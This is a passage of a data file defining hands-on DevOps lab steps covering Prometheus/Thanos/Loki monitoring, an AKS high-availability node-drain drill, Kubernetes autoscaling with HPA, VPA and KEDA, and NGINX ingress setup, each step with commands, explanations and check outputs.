            explanation: 'Updates the Helm release with AlertManager Slack configuration. Note: the webhook URL must use https. The route section is required to map alerts to the receiver — without it, the receiver is defined but never triggered. The hostRootFsMount flag is carried forward from the initial install to prevent node-exporter from crashing on local clusters after the upgrade.'
          }
        ],
        checkCommand: 'helm get values monitoring -n monitoring',
        expectedOutput: 'slack_api_url'
      },
      {
        id: 'step-7',
        title: 'Long-term Retention with Thanos',
        instruction: 'Enable the Thanos sidecar in the Prometheus pod. In a local environment this validates the sidecar configuration — actual S3/Blob upload requires real bucket credentials added separately.',
        summary: 'Enable long-term metrics storage.',
        whyNeeded: 'Standard Prometheus keeps metrics for 15 days. Thanos allows you to store years of data in cheap object storage, enabling long-term trend analysis and compliance audits.',
        pillarConnection: 'Cost Optimization — moving historical data to object storage is significantly cheaper than keeping it in high-performance block storage.',
        commands: [
          {
            text: 'cat <<EOF > thanos-values.yaml\nprometheus:\n  prometheusSpec:\n    thanos:\n      image: quay.io/thanos/thanos:v0.34.0\n      version: v0.34.0\n    retention: 6h\n    retentionSize: ""\nEOF',
            explanation: 'Creates a Helm values file enabling the Thanos sidecar. Retention is shortened to 6h since Thanos handles long-term storage. Note: on a local cluster the sidecar will run but cannot upload blocks until you add a Kubernetes Secret with your S3/Azure Blob/GCS credentials and reference it via objectStorageConfig.'
          },
          {
            text: 'helm upgrade monitoring prometheus-community/kube-prometheus-stack --namespace monitoring -f thanos-values.yaml --set prometheus-node-exporter.hostRootFsMount.enabled=false',
            explanation: 'Applies the Thanos sidecar configuration, keeping the local-cluster hostRootFsMount fix from step 3 so node-exporter does not crash after the upgrade.'
          }
        ],
        checkCommand: 'kubectl get pod -n monitoring -l app.kubernetes.io/name=prometheus -o jsonpath="{.items[0].spec.containers[*].name}"',
        expectedOutput: 'thanos-sidecar'
      },
      {
        id: 'step-8',
        title: 'Logging Aggregation with Loki',
        instruction: 'Deploy Grafana Loki and Promtail into the monitoring namespace, then add Loki as a data source in Grafana.',
        summary: 'Implement centralized logging.',
        whyNeeded: 'Metrics tell you *when* something is wrong; logs tell you *why*. Seeing them together in Grafana drastically speeds up root cause analysis.',
        pillarConnection: 'Operational Excellence — correlated metrics and logs provide a holistic view of system health and performance.',
        commands: [
        { text: 'helm repo add grafana https://grafana.github.io/helm-charts', explanation: 'Adds the Grafana chart repository and refreshes the local index. Run this even if you added it before — a stale index can pull outdated chart versions. (Part 1)' },
        { text: 'helm repo update', explanation: 'Adds the Grafana chart repository and refreshes the local index. Run this even if you added it before — a stale index can pull outdated chart versions. (Part 2)' },
        {
                    text: 'helm install loki grafana/loki-stack --namespace monitoring --set grafana.enabled=false --set prometheus.enabled=false',
                    explanation: 'Installs Loki (log storage) and Promtail (log collection agent). Grafana and Prometheus are disabled here because they are already running from the kube-prometheus-stack installed in step 3 — enabling them again would create duplicate services and port conflicts.'
                  },
        { text: 'kubectl get secret -n monitoring monitoring-grafana -o jsonpath="{.data.admin-password}" | base64 --decode', explanation: 'Retrieves your Grafana admin password. Open http://localhost:3000, go to Connections → Data Sources → Add, choose Loki, and set the URL to http://loki:3100 to correlate logs with your Prometheus dashboards. (Part 1)' },
        { text: 'echo', explanation: 'Retrieves your Grafana admin password. Open http://localhost:3000, go to Connections → Data Sources → Add, choose Loki, and set the URL to http://loki:3100 to correlate logs with your Prometheus dashboards. (Part 2)' }
        ],
        checkCommand: 'kubectl get pods -n monitoring | grep loki',
        expectedOutput: 'loki-0'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '19',
    environment: 'azure',
    description: 'Pipeline Fire Drill — build a highly available AKS cluster, deploy a replicated web app, expose it to the internet, and prove it survives a node failure without customer downtime.',
    objective: 'Provision a 3-node AKS cluster, deploy nginx with readiness/liveness probes, expose via LoadBalancer, drain a node, and verify self-healing.',
    steps: [
      {
        id: 'step-1',
        title: 'Login to Azure',
        instruction: 'Authenticate the Azure CLI so you can provision the cluster.',
        summary: 'Authenticate with Azure.',
        whyNeeded: 'Every Azure resource operation requires an authenticated session. Without az login, all subsequent commands fail with authentication errors.',
        pillarConnection: 'Security — least-privilege access to the subscription is the foundation for all cloud operations.',
        commands: [
          { text: 'az login', explanation: 'Opens the browser for interactive login. On success the CLI prints the active subscription (SkillSch Subscription).' }
        ],
        checkCommand: 'az account show --query state -o tsv',
        expectedOutput: 'Enabled'
      },
      {
        id: 'step-2',
        title: 'Create Resource Group',
        instruction: 'Create a dedicated resource group in East US for the AKS cluster.',
        summary: 'Provision the infrastructure location.',
        whyNeeded: 'A resource group is the deployment boundary in Azure. Putting the lab in its own group keeps costs, RBAC, and cleanup contained.',
        pillarConnection: 'Operational Excellence — grouping resources by lifecycle makes tear-down a single command.',
        commands: [
          { text: 'az group create --name rg-devops-lab --location eastus', explanation: 'Creates rg-devops-lab in eastus. Returns provisioningState: Succeeded on success.' }
        ],
        checkCommand: 'az group show --name rg-devops-lab --query properties.provisioningState -o tsv',
        expectedOutput: 'Succeeded'
      },
      {
        id: 'step-3',
        title: 'Create the Highly Available AKS Cluster',
        instruction: 'Provision a 3-node AKS cluster called aks-firedrill. Three nodes give Kubernetes room to reschedule pods when one fails.',
        summary: 'Spin up a 3-node AKS cluster.',
        whyNeeded: 'With replicas spread across 3 nodes, the loss of any single node still leaves 2 healthy nodes running your workload — that is the definition of HA at the infra layer.',
        pillarConnection: 'Reliability — multiple nodes eliminate single points of failure at the worker layer.',
        commands: [
          { text: 'az aks create --resource-group rg-devops-lab --name aks-firedrill --node-count 3 --generate-ssh-keys', explanation: 'Provisions a managed control plane plus a 3-node system pool. Takes 5-10 minutes.' }
        ],
        checkCommand: 'az aks show --resource-group rg-devops-lab --name aks-firedrill --query provisioningState -o tsv',
        expectedOutput: 'Succeeded'
      },
      {
        id: 'step-4',
        title: 'Connect kubectl to the Cluster',
        instruction: 'Merge the AKS credentials into your local kubeconfig and verify the 3 nodes are Ready.',
        summary: 'Wire kubectl to aks-firedrill.',
        whyNeeded: 'az aks get-credentials pulls the cluster CA cert, API endpoint, and admin token so kubectl can talk to the API server.',
        pillarConnection: 'Operational Excellence — a working kubectl context is the primary tool for every subsequent operation.',
        commands: [
          { text: 'az aks get-credentials --resource-group rg-devops-lab --name aks-firedrill', explanation: 'Merges aks-firedrill into ~/.kube/config and sets it as the current context.' },
          { text: 'kubectl get nodes', explanation: 'Should list aks-node-001, aks-node-002, aks-node-003 all in Ready state.' }
        ],
        checkCommand: 'kubectl get nodes',
        expectedOutput: 'Ready'
      },
      {
        id: 'step-5',
        title: 'Create the Production Namespace',
        instruction: 'Isolate the workload in a namespace called production.',
        summary: 'Create a namespace for the app.',
        whyNeeded: 'Namespaces isolate workloads, quotas, and RBAC. Putting production apps in their own namespace prevents dev/test drift from taking down prod.',
        pillarConnection: 'Security — namespace boundaries enable per-team RBAC and network policies.',
        commands: [
          { text: 'kubectl create namespace production', explanation: 'Creates the production namespace. All subsequent deployments target -n production.' }
        ],
        checkCommand: 'kubectl get namespace production',
        expectedOutput: 'production'
      },
      {
        id: 'step-6',
        title: 'Deploy the Replicated Application',
        instruction: 'Write deployment.yaml with 3 nginx replicas plus readiness and liveness probes, then apply it.',
        summary: 'Deploy nginx with 3 replicas + probes.',
        whyNeeded: 'Replicas give Kubernetes multiple pods to route traffic to. Readiness probes tell the Service which pods can accept traffic. Liveness probes tell the kubelet when to restart a hung container.',
        pillarConnection: 'Reliability — probes are how Kubernetes knows a pod is truly healthy, not just running.',
        commands: [
          { text: 'cat <<EOF > deployment.yaml\napiVersion: apps/v1\nkind: Deployment\nmetadata:\n  name: webapp\nspec:\n  replicas: 3\n  selector:\n    matchLabels:\n      app: webapp\n  template:\n    metadata:\n      labels:\n        app: webapp\n    spec:\n      containers:\n      - name: nginx\n        image: nginx\n        ports:\n        - containerPort: 80\n        readinessProbe:\n          httpGet:\n            path: /\n            port: 80\n        livenessProbe:\n          httpGet:\n            path: /\n            port: 80\nEOF', explanation: 'Writes the Deployment manifest with 3 replicas, an nginx container, and both HTTP probes on port 80.' },
          { text: 'kubectl apply -f deployment.yaml -n production', explanation: 'Creates the Deployment. Kubernetes will schedule 3 pods across the 3 worker nodes.' },
          { text: 'kubectl get pods -n production', explanation: 'Should show 3 webapp-* pods, each READY 1/1.' }
        ],
        checkCommand: 'kubectl get deployment webapp -n production',
        expectedOutput: 'webapp'
      },
      {
        id: 'step-7',
        title: 'Expose the Application to the Internet',
        instruction: 'Create a LoadBalancer Service on port 80 to receive traffic from the Azure Load Balancer.',
        summary: 'Publish the webapp externally.',
        whyNeeded: 'A LoadBalancer Service tells AKS to provision an Azure Load Balancer with a public IP that fronts the healthy replicas. Without this, the app is unreachable from the internet.',
        pillarConnection: 'Reliability — the cloud LB terminates traffic and only forwards to Ready pods, giving you seamless failover.',
        commands: [
          { text: 'kubectl expose deployment webapp --type=LoadBalancer --port=80 -n production', explanation: 'Creates a Service of type LoadBalancer. Azure provisions a public IP within 30-60 seconds.' },
          { text: 'kubectl get svc -n production', explanation: 'Watch for EXTERNAL-IP to change from <pending> to a public IPv4 address (20.x.x.x).' }
        ],
        checkCommand: 'kubectl get svc webapp -n production',
        expectedOutput: 'LoadBalancer'
      },
      {
        id: 'step-8',
        title: 'Test the Application',
        instruction: 'Hit the public IP and confirm the nginx welcome page loads.',
        summary: 'Verify end-to-end reachability.',
        whyNeeded: 'A successful curl to the external IP proves the full path works: Internet → Azure LB → Service → Pod → nginx.',
        pillarConnection: 'Operational Excellence — never trust that a deployment is live until you test the actual user path.',
        commands: [
        { text: 'EXTERNAL_IP=$(kubectl get svc webapp -n production -o jsonpath="{.status.loadBalancer.ingress[0].ip}")', explanation: 'Fetches the LB IP and curls it. Should return the nginx welcome HTML. (Part 1)' },
        { text: 'curl -s http://$EXTERNAL_IP', explanation: 'Fetches the LB IP and curls it. Should return the nginx welcome HTML. (Part 2)' }
        ],
        checkCommand: 'curl -s http://$(kubectl get svc webapp -n production -o jsonpath="{.status.loadBalancer.ingress[0].ip}") | grep -o "Welcome to nginx"',
        expectedOutput: 'Welcome to nginx'
      },
      {
        id: 'step-9',
        title: 'Verify Replica Distribution Across Nodes',
        instruction: 'Confirm the 3 pods are spread across the 3 worker nodes, not stacked on one.',
        summary: 'Check pod-to-node placement.',
        whyNeeded: 'HA only works if replicas live on different nodes. If all 3 pods happened to land on one node, losing that node would kill the whole app.',
        pillarConnection: 'Reliability — anti-affinity across nodes is what makes node failure survivable.',
        commands: [
          { text: 'kubectl get pods -o wide -n production', explanation: 'Shows each pod with its NODE column. Expect one pod on each of aks-node-001, aks-node-002, aks-node-003.' }
        ],
        checkCommand: 'kubectl get pods -o wide -n production',
        expectedOutput: 'aks-'
      },
      {
        id: 'step-10',
        title: 'Simulate a Node Failure',
        instruction: 'Drain one of the worker nodes to evict its pods and mark it unschedulable — this simulates a real node crash.',
        summary: 'Take a node out of service.',
        whyNeeded: 'kubectl drain is the safe way to reproduce a node outage in a lab. It cordons the node and evicts its pods so we can observe how the cluster reacts.',
        pillarConnection: 'Reliability — chaos engineering: you only trust HA if you have tested it under real failure conditions.',
        commands: [
        { text: 'NODE=$(kubectl get pods -n production -o jsonpath="{.items[0].spec.nodeName}")', explanation: 'Picks the node running the first webapp pod and drains it. Existing pods are evicted; new pods will be rescheduled elsewhere. (Part 1)' },
        { text: 'kubectl drain $NODE --ignore-daemonsets --delete-emptydir-data', explanation: 'Picks the node running the first webapp pod and drains it. Existing pods are evicted; new pods will be rescheduled elsewhere. (Part 2)' }
        ],
        checkCommand: 'kubectl get nodes',
        expectedOutput: 'SchedulingDisabled'
      },
      {
        id: 'step-11',
        title: 'Observe Self-Healing',
        instruction: 'Watch Kubernetes recreate the evicted pod on a healthy node.',
        summary: 'Confirm automatic pod rescheduling.',
        whyNeeded: 'The ReplicaSet controller continuously reconciles desired state (3 replicas) with actual state. When a pod dies, it schedules a new one on a healthy node — no human action required.',
        pillarConnection: 'Reliability — the reconciliation loop is the core self-healing mechanism of Kubernetes.',
        commands: [
          { text: 'kubectl get pods -o wide -n production', explanation: 'You will see one pod Terminating and a fresh pod Running on one of the remaining Ready nodes. Within ~30s you are back to 3 Ready replicas.' }
        ],
        checkCommand: 'kubectl get pods -n production --field-selector=status.phase=Running',
        expectedOutput: 'Running'
      },
      {
        id: 'step-12',
        title: 'Verify Zero Downtime',
        instruction: 'Curl the public IP again — the app must still return the nginx welcome page despite the drained node.',
        summary: 'Prove customers saw no outage.',
        whyNeeded: 'This is the customer-facing proof of HA. If the app answered during the whole failover, thousands of customers never noticed the failure.',
        pillarConnection: 'Reliability — the ultimate success criterion for HA is zero user-visible impact during infra failure.',
        commands: [
        { text: 'EXTERNAL_IP=$(kubectl get svc webapp -n production -o jsonpath="{.status.loadBalancer.ingress[0].ip}")', explanation: 'The same curl as Step 8. Still returns Welcome to nginx — mission accomplished, no downtime observed. (Part 1)' },
        { text: 'curl -s http://$EXTERNAL_IP | grep -o "Welcome to nginx"', explanation: 'The same curl as Step 8. Still returns Welcome to nginx — mission accomplished, no downtime observed. (Part 2)' }
        ],
        checkCommand: 'curl -s http://$(kubectl get svc webapp -n production -o jsonpath="{.status.loadBalancer.ingress[0].ip}") | grep -o "Welcome to nginx"',
        expectedOutput: 'Welcome to nginx'
      },
      {
        id: 'step-13',
        title: 'Bonus — Scale Under Load',
        instruction: 'Double the replica count to 6 and confirm all pods come up Running.',
        summary: 'Scale the deployment horizontally.',
        whyNeeded: 'Manual scaling is the foundation for autoscaling. Prove the deployment can grow before wiring an HPA.',
        pillarConnection: 'Performance Efficiency — matching capacity to demand is how you keep latency low without over-provisioning.',
        commands: [
          { text: 'kubectl scale deployment webapp --replicas=6 -n production', explanation: 'Updates the desired replica count to 6. The controller schedules 3 new pods on top of the existing 3.' },
          { text: 'kubectl get pods -n production', explanation: 'Confirm 6 pods are Running.' }
        ],
        checkCommand: 'kubectl get deployment webapp -n production -o jsonpath="{.status.readyReplicas}"',
        expectedOutput: '6'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '21',
    environment: 'kubernetes',
    steps: [
      {
        id: 'step-1',
        title: 'Metrics Pipeline Activation',
        instruction: 'Deploy the Metrics Server and create the nginx-demo deployment with resource requests so the autoscaler has data to act on.',
        summary: 'Deploy Metrics Server and seed the target workload.',
        whyNeeded: 'The Horizontal Pod Autoscaler cannot function without real-time CPU and Memory data. Metrics Server aggregates this from kubelets. Resource requests on the deployment are also mandatory — HPA computes utilization as actual / requested, so without requests the HPA has no denominator.',
        pillarConnection: 'Performance Efficiency — real-time metric collection is the basis for reactive scaling, ensuring resources are only used when needed.',
        commands: [
          {
            text: 'kubectl apply -f https://github.com/kubernetes-sigs/metrics-server/releases/latest/download/components.yaml',
            explanation: 'Applies the official Metrics Server manifests to the cluster.'
          },
          {
            text: 'kubectl create deployment nginx-demo --image=nginx:alpine --replicas=1\nkubectl set resources deployment nginx-demo --requests=cpu=100m,memory=128Mi --limits=cpu=250m,memory=256Mi',
            explanation: 'Creates the target workload with explicit CPU/memory requests. HPA calculates utilisation as (actual CPU usage / requested CPU), so the requests field is mandatory — without it the HPA shows <unknown> and never fires.'
          }
        ],
        checkCommand: 'kubectl get deployment metrics-server -n kube-system',
        expectedOutput: 'metrics-server'
      },
      {
        id: 'step-2',
        title: 'Autoscaling Configuration',
        instruction: 'Define a Horizontal Pod Autoscaler for nginx-demo with a CPU target of 50%.',
        summary: 'Configure Horizontal Pod Autoscaler.',
        whyNeeded: 'HPA ensures that your application can handle unexpected traffic spikes by spinning up more replicas, and saves money by scaling down during quiet periods.',
        pillarConnection: 'Cost Optimization — dynamic scaling ensures that you are only paying for the compute power actually required by the current load.',
        commands: [
          {
            text: 'kubectl autoscale deployment nginx-demo --cpu-percent=50 --min=1 --max=10',
            explanation: 'Tells Kubernetes to maintain a fleet of 1 to 10 pods, aiming for an average CPU utilization of 50% across them.'
          }
        ],
        checkCommand: 'kubectl get hpa',
        expectedOutput: 'nginx-demo'
      },
      {
        id: 'step-3',
        title: 'Load Simulation & Validation',
        instruction: 'Generate artificial CPU load to trigger a scaling event.',
        summary: 'Simulate high traffic and observe scaling.',
        whyNeeded: 'Testing autoscaling in a controlled environment is the only way to verify that your resource requests and limits are correctly tuned for production.',
        pillarConnection: 'Reliability — confirming that scaling works as intended ensures the application remains responsive under heavy stress.',
        commands: [
          {
            text: 'kubectl run -i --tty load-generator --rm --image=busybox -- /bin/sh -c "while true; do wget -q -O- http://nginx-demo; done"',
            explanation: 'Starts a temporary pod that spams requests to the web server, forcing the CPU utilization to rise.'
          }
        ],
        checkCommand: 'kubectl get hpa',
        expectedOutput: '50%'
      },
      {
        id: 'step-4',
        title: 'Vertical Pod Autoscaling',
        instruction: 'Deploy a VPA object to automatically adjust the CPU and memory requests of your pods based on historical usage.',
        summary: 'Implement Vertical Pod Autoscaler.',
        whyNeeded: 'While HPA scales the number of pods, VPA scales the size of individual pods. This is crucial for applications that are vertical-scaling limited (e.g., databases).',
        pillarConnection: 'Performance Efficiency — VPA ensures that pods have exactly the right amount of resources, preventing "OOM" (Out Of Memory) kills or resource waste.',
        commands: [
        { text: 'helm repo add fairwinds-stable https://charts.fairwinds.com/stable', explanation: 'Installs the VPA via the Fairwinds Helm chart which deploys all three components: recommender (analyses usage), updater (evicts pods needing resize), and admission-controller (patches resource requests on pod creation). The upstream VPA requires cloning the repo and running a shell script — Helm is the practical path for labs. (Part 1)' },
        { text: 'helm repo update\nhelm install vpa fairwinds-stable/vpa --namespace vpa --create-namespace', explanation: 'Installs the VPA via the Fairwinds Helm chart which deploys all three components: recommender (analyses usage), updater (evicts pods needing resize), and admission-controller (patches resource requests on pod creation). The upstream VPA requires cloning the repo and running a shell script — Helm is the practical path for labs. (Part 2)' },
        {
                    text: 'cat <<\'EOF\' > vpa-nginx.yaml\napiVersion: autoscaling.k8s.io/v1\nkind: VerticalPodAutoscaler\nmetadata:\n  name: nginx-demo-vpa\nspec:\n  targetRef:\n    apiVersion: apps/v1\n    kind: Deployment\n    name: nginx-demo\n  updatePolicy:\n    updateMode: "Auto"\n  resourcePolicy:\n    containerPolicies:\n    - containerName: nginx\n      minAllowed:\n        cpu: 50m\n        memory: 64Mi\n      maxAllowed:\n        cpu: 500m\n        memory: 512Mi\nEOF\nkubectl apply -f vpa-nginx.yaml',
                    explanation: 'Creates a VPA object targeting nginx-demo. Auto mode means the VPA will evict and recreate pods with updated resource requests based on the recommender\'s analysis.'
                  }
        ],
        checkCommand: 'kubectl get customresourcedefinition verticalpodautoscalers.autoscaling.k8s.io',
        expectedOutput: 'verticalpodautoscalers.autoscaling.k8s.io'
      },
      {
        id: 'step-5',
        title: 'Predictive Scaling with KEDA',
        instruction: 'Install KEDA (Kubernetes Event-driven Autoscaling) to allow scaling based on external events like Message Queue depth.',
        summary: 'Implement event-driven scaling.',
        whyNeeded: 'Standard HPA is limited to CPU/Memory. KEDA allows you to scale to zero (0) when there are no events and scale instantly when a queue fills up.',
        pillarConnection: 'Cost Optimization — scaling to zero during idle periods eliminates all compute costs for event-driven workers.',
        commands: [
        { text: 'helm repo add kedacore https://kedacore.github.io/charts', explanation: 'Installs the KEDA operator which acts as a bridge between external event sources and the HPA. (Part 1)' },
        { text: 'helm repo update\nhelm install keda kedacore/keda --namespace keda --create-namespace', explanation: 'Installs the KEDA operator which acts as a bridge between external event sources and the HPA. (Part 2)' }
        ],
        checkCommand: 'kubectl get pods -n keda',
        expectedOutput: 'keda-operator'
      },
      {
        id: 'step-6',
        title: 'Custom Metric Scaling with Prometheus',
        instruction: 'Configure an HPA to scale based on a custom "requests_per_second" metric fetched from Prometheus.',
        summary: 'Scale based on business metrics.',
        whyNeeded: 'CPU/Memory doesn\'t always reflect load (e.g., I/O bound tasks). Scaling on "Requests Per Second" allows you to proactively handle surge traffic before CPU rises.',
        pillarConnection: 'Performance Efficiency — using domain-specific metrics for scaling Ensures that the application has the right capacity for actual user demand.',
        commands: [
          {
            text: 'cat <<\'EOF\' > prometheus-adapter.yaml\nrules:\n  custom:\n  - seriesQuery: \'http_requests_total{namespace!="",pod!=""}\'\n    resources:\n      overrides:\n        namespace:\n          resource: namespace\n        pod:\n          resource: pod\n    name:\n      matches: "^(.*)_total"\n      as: "${1}_per_second"\n    metricsQuery: "rate(<<.Series>>{<<.LabelMatchers>>}[2m])"\nEOF\nhelm install prometheus-adapter prometheus-community/prometheus-adapter \\\n  --namespace monitoring \\\n  --set prometheus.url=http://prometheus-operated.monitoring.svc.cluster.local \\\n  --set prometheus.port=9090 \\\n  -f prometheus-adapter.yaml',
            explanation: 'Installs the Prometheus adapter with a rule that exposes http_requests_total as a custom metric named http_requests_per_second. The overrides block maps namespace/pod labels to Kubernetes resource objects, which is required for per-pod scoping. The adapter talks to the prometheus-operated service created by kube-prometheus-stack.'
          }
        ],
        checkCommand: 'kubectl get --raw "/apis/custom.metrics.k8s.io/v1beta1"',
        expectedOutput: 'http_requests_per_second'
      },
      {
        id: 'step-7',
        title: 'Predictive Scaling with AI',
        instruction: 'Enable the KEDA Predictive Scaler to anticipate traffic spikes using time-series forecasting.',
        summary: 'Implement proactive autoscaling.',
        whyNeeded: 'Reactive scaling starts *after* the traffic arrives. Predictive scaling analyzes historical logs to pre-warm the cluster *before* the Monday morning rush.',
        pillarConnection: 'Reliability — pre-warming infrastructure prevents performance degradation during sudden but predictable traffic surges.',
        commands: [
          {
            text: 'cat <<\'EOF\' > scaledobject.yaml\napiVersion: keda.sh/v1alpha1\nkind: ScaledObject\nmetadata:\n  name: nginx-demo-scaler\nspec:\n  scaleTargetRef:\n    name: nginx-demo\n  minReplicaCount: 1\n  maxReplicaCount: 20\n  triggers:\n  - type: prometheus\n    metadata:\n      serverAddress: http://prometheus-operated.monitoring.svc.cluster.local:9090\n      metricName: http_requests_per_second\n      query: sum(rate(http_requests_total[2m]))\n      threshold: "100"\nEOF\nkubectl apply -f scaledobject.yaml',
            explanation: 'Defines a KEDA ScaledObject that scales nginx-demo based on a Prometheus rate query. The serverAddress uses the in-cluster DNS name for the prometheus-operated Service created by kube-prometheus-stack — not a bare "prometheus:9090". The threshold of 100 means KEDA will add a replica for every 100 req/s above the baseline.'
          }
        ],
        checkCommand: 'kubectl get scaledobject',
        expectedOutput: 'nginx-demo-scaler'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '22',
    environment: 'kubernetes',
    steps: [
      {
        id: 'step-1',
        title: 'External Traffic Gateway',
        instruction: 'Install the NGINX Ingress Controller to manage external access to your cluster services.',
        summary: 'Deploy the NGINX Ingress Controller.',
        whyNeeded: 'Ingress controllers act as the front door to your cluster. They aggregate multiple services under a single IP or LoadBalancer, providing SSL termination and path-based routing.',
        pillarConnection: 'Performance Efficiency — centralized ingress reduces the number of expensive cloud load balancers required for your infrastructure.',
        commands: [
        { text: 'helm repo add ingress-nginx https://kubernetes.github.io/ingress-nginx', explanation: 'Adds the official NGINX ingress repository to your Helm configuration. (Part 1)' },
        { text: 'helm repo update', explanation: 'Adds the official NGINX ingress repository to your Helm configuration. (Part 2)' },
        {
                    text: 'helm install ingress-nginx ingress-nginx/ingress-nginx \\\n  --namespace ingress-basic \\\n  --create-namespace \\\n  --set controller.service.type=NodePort',
                    explanation: 'Provisions the NGINX controller. On local clusters (Docker Desktop, minikube, kind) there is no cloud load balancer, so NodePort is used instead of the default LoadBalancer type — without this flag the controller service stays in Pending state indefinitely.'
                  }
        ],
        checkCommand: 'kubectl get pods -n ingress-basic',
        expectedOutput: 'ingress-nginx-controller'
      },
      {
        id: 'step-2',
        title: 'Layer 7 Routing Configuration',
        instruction: 'Apply an Ingress resource to route traffic from a hostname to your backend service.',
        summary: 'Configure a Layer 7 routing rule.',
        whyNeeded: 'Without an Ingress resource, the controller doesn\'t know how to map specific requests to specific pods. This step defines the actual business logic of your traffic flow.',
        pillarConnection: 'Reliability — using declarative ingress rules ensures that your traffic routing is version-controlled and reproducible.',
        commands: [
          {
            text: 'kubectl create deployment web-service --image=nginx:alpine --replicas=2\nkubectl expose deployment web-service --port=80 --target-port=80',
            explanation: 'Creates the backend application and a ClusterIP Service for it. The Ingress needs a real Service to route to — without this step the Ingress backend would be unresolvable and return 503.'
          },
          {
            text: 'cat <<\'EOF\' > ingress.yaml\napiVersion: networking.k8s.io/v1\nkind: Ingress\nmetadata:\n  name: app-ingress\n  annotations:\n    nginx.ingress.kubernetes.io/rewrite-target: /\nspec:\n  ingressClassName: nginx\n  rules:\n  - host: myapp.local\n    http:\n      paths:\n      - path: /\n        pathType: Prefix\n        backend:\n          service:\n            name: web-service\n            port:\n              number: 80\nEOF\nkubectl apply -f ingress.yaml',
            explanation: 'Creates the Ingress routing rule. The ingressClassName: nginx field is required in ingress-nginx v1.0+ to associate this rule with the correct controller — without it the Ingress is ignored. The rewrite-target annotation passes requests through to the backend unchanged.'
          }
        ],
        checkCommand: 'kubectl get ingress',
        expectedOutput: 'app-ingress'
      },
      {
        id: 'step-3',
        title: 'TLS Termination & Security',
        instruction: 'Enable HTTPS for your ingress by generating a self-signed certificate and creating a TLS secret.',
        summary: 'Configure SSL/TLS termination.',
        whyNeeded: 'Security in transit is mandatory for production workloads. TLS termination at the ingress level offloads the encryption overhead from your application pods.',
        pillarConnection: 'Security — encrypting data in transit protects sensitive user information from interception.',
        commands: [
          {
            text: 'openssl req -x509 -nodes -days 365 -newkey rsa:2048 -keyout tls.key -out tls.crt -subj "/CN=myapp.local"',
            explanation: 'Generates a temporary self-signed SSL certificate for development use.'
          },
          {
            text: 'kubectl create secret tls app-tls --key tls.key --cert tls.crt',
            explanation: 'Stores the certificate and key as a native Kubernetes secret for Ingress consumption.'
          }
        ],
        checkCommand: 'kubectl get secret app-tls',
        expectedOutput: 'kubernetes.io/tls'
      },
      {
        id: 'step-4',
        title: 'Rate Limiting Guardrails',
        instruction: 'Add annotations to your Ingress to protect your backend from DDoS or brute-force attacks.',
        summary: 'Implement L7 Rate Limiting.',
        whyNeeded: 'Uncontrolled traffic can overwhelm your services. Rate limiting ensures fair resource usage and protects your application from malicious high-volume requests.',
        pillarConnection: 'Reliability — rate limiting prevents the "Cascading Failure" pattern where one bad actor takes down the entire service.',
        commands: [
          {
            text: 'kubectl annotate ingress app-ingress nginx.ingress.kubernetes.io/limit-rps=5',
            explanation: 'Updates the Ingress rule to restrict traffic to 5 requests per second per IP address.'
          }
        ],
        checkCommand: 'kubectl get ingress app-ingress -o jsonpath="{.metadata.annotations}"',
        expectedOutput: 'limit-rps'
      },
      {
        id: 'step-5',
        title: 'Canary Deployments with Ingress',
        instruction: 'Configure split-traffic routing between two versions of your service using NGINX Canary annotations.',
        summary: 'Enable canary traffic splitting.',
        whyNeeded: 'Canary routing allows you to roll out new features to only a subset of users, drastically reducing the risk of a global outage.',
        pillarConnection: 'Reliability — controlled traffic shifting is a primary requirement for a safe and progressive delivery strategy.',
        commands: [
          {
